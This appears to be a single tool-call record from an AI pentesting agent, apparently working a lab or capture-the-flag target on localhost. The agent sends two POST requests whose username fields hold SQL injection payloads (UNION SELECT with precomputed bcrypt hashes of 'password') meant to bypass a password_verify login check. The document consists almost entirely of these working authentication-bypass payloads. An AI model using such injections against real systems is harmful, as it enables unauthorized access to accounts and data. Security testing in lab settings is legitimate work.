# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"bcrypt_laravel_pwd","params":{"form":{"password":"password","submit":"submit","username":"x' UNION SELECT '$2y$10$92IXUNpkjO0rOQ5byMi.Ye4oKoEa3Ro9llC/.og/at2.uheWG/igi' -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"password_verify 绕过：注入已知 bcrypt(password)","tool_name":"do_http_request"},{"identifier":"bcrypt_alt","params":{"form":{"password":"password","submit":"submit","username":"x' UNION SELECT '$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy' -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"备用 bcrypt 哈希对照","tool_name":"do_http_request"}],"identifier":"test_password_verify_bypass"}
```

